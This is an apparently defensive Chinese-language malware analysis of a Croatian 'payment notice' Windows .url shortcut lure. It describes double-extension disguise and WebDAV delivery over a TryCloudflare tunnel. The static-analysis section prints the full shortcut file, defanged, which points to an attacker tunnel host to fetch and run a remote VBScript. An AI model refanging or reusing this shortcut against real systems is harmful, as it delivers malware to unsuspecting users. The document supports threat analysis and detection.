# [sample] WinURL_TryCloudflare_2026Nov_CroatianPaymentWebDAV_9bfc5bc5（2026-11-30 `Obavijest_o_placanju.pdf.url`：TryCloudflare `@SSL/DavWWWRoot` 远程加载 `document.vbs` 实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式双扩展名诱饵与云隧道 WebDAV 远程脚本投递
* **活跃时间与地区**：2026-11-30 首次捕获（MalwareBazaar 入库） · 交付名使用克罗地亚语“付款通知”主题，面向 Windows 桌面用户；原档案未披露实际感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵文件名与载体**：`Obavijest_o_placanju.pdf.url`（MalwareBazaar 元数据记录交付名；Windows `InternetShortcut` 纯文本，体积 `242` 字节）
  * **恶意家族与图标配置**：`TryCloudflare-WebDAV-URL` · `IconFile=C:\Windows\system32\url[.]dll`、`IconIndex=0`
  * **远程隧道与目标脚本（已去活）**：`file://treasurer-dietary-designed-conversation[.]trycloudflare[.]com@SSL/DavWWWRoot/document[.]vbs`（远端 `document[.]vbs` 未包含于当前单包归档内）
  * **SHA-256**：`9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62`（加密归档 SHA-256：`611c6c93775ca24343f78fceab6011295ed4fc9692128b4f95eee948ef115f53`，体积 `475` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TryCloudflare-WebDAV-URL_9bfc5bc539ab_9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TryCloudflare-WebDAV-URL_9bfc5bc539ab0b9a.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：付款通知双扩展名快捷方式投递

* **行为序列与强迫交互**：
  1. 攻击者投递仅 242 字节的零本地载荷 `.url` 文本文件（元数据记录交付名为克罗地亚语付款通知 `Obavijest_o_placanju.pdf.url`），借系统默认隐藏 `.url` 扩展名呈现“PDF 付款回单”假象。
  2. 文件本地不含任何可执行二进制、授权弹窗或密码表单，以轻量化纯文本快捷方式绕过常规附件内容检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体不含界面文案或权限请求文本）。

#### 阶段 2：`file://` 协议挂载 TryCloudflare `@SSL/DavWWWRoot`

* **行为序列与强迫交互**：
  1. 受害者双击打开后，系统根据 `URL=file://treasurer-dietary-designed-conversation[.]trycloudflare[.]com@SSL/DavWWWRoot/document[.]vbs` 调用 WebClient 服务挂载临时 Cloudflare 隧道 WebDAV 共享。
  2. 一次性 `trycloudflare[.]com` 免费子域支持快速轮换，增加固定域名黑名单封堵难度；部分仅匹配 `http(s)` 的解析器易遗漏 `file://` WebDAV 指向。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：远程拉起 `document.vbs` 与静态边界

* **行为序列与强迫交互**：
  1. 挂载完成后由系统脚本宿主直接拉起远端 `document[.]vbs` 脚本执行二阶段载荷。
  2. 静态边界：本地归档仅存该 242 字节 `.url` 文件，远端 `document[.]vbs` 内容及其实际投递的木马家族均未在本地样本包中留存，具体后渗透能力需依赖动态取证。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`file://` WebDAV 隧道指向与标准属性头（已去活）**：
  * 全文为 242 字节明文 ASCII InternetShortcut 文本，包含标准快捷方式 CLSID `{000214A0-0000-0000-C000-000000000046}`、`Prop3=19,9` 及 `url[.]dll,0` 图标引用，直接通过 `file://` + `@SSL/DavWWWRoot` 定位远端 `.vbs` 脚本：
```ini
[{000214A0-0000-0000-C000-000000000046}]
Prop3=19,9
[InternetShortcut]
IDList=
URL=file://treasurer-dietary-designed-conversation[.]trycloudflare[.]com@SSL/DavWWWRoot/document[.]vbs
HotKey=0
IconIndex=0
IconFile=C:\Windows\system32\url[.]dll
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于原档案记录与本地落盘实样静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62/](https://bazaar.abuse.ch/sample/9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62/)
  * **完整 SHA-256**：`9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62`（加密归档 SHA-256：`611c6c93775ca24343f78fceab6011295ed4fc9692128b4f95eee948ef115f53`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TryCloudflare-WebDAV-URL_9bfc5bc539ab_9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TryCloudflare-WebDAV-URL_9bfc5bc539ab0b9a.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\9bfc5bc539ab0b9a\9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\9bfc5bc539ab0b9ac055f73b8b02cbecf7ee3ad2a336053868e0607f2fe5dc62.zip`（归档密码 `infected`）
